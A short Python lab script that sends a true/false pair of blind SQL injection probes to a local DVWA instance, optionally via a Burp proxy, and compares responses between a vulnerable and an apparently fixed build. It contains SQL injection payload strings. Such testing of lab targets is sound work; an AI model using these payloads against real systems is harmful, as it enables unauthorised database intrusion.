"""A pair of boolean probes, optionally routed through the real Burp proxy."""
import argparse
import json
from urllib.parse import urlencode
from lab4.client import Client

parser = argparse.ArgumentParser()
parser.add_argument('--proxy')
parser.add_argument('--fixed', action='store_true')
args = parser.parse_args()
c = Client('http://127.0.0.1:' + ('4281' if args.fixed else '4280'), args.proxy)
if not args.fixed:
    c.dvwa_login()
report = []
for value in ("1' AND '1'='1", "1' AND '1'='2"):
    path = '/vulnerabilities/sqli_blind/?' + urlencode({'id': value, 'Submit': 'Submit'})
    status, body = c.request(path)
    report.append({'path': path, 'status': status, 'exists': 'User ID exists in the database.' in body, 'missing': 'MISSING' in body})
print(json.dumps({'proxy': args.proxy, 'requests': report}, indent=2))
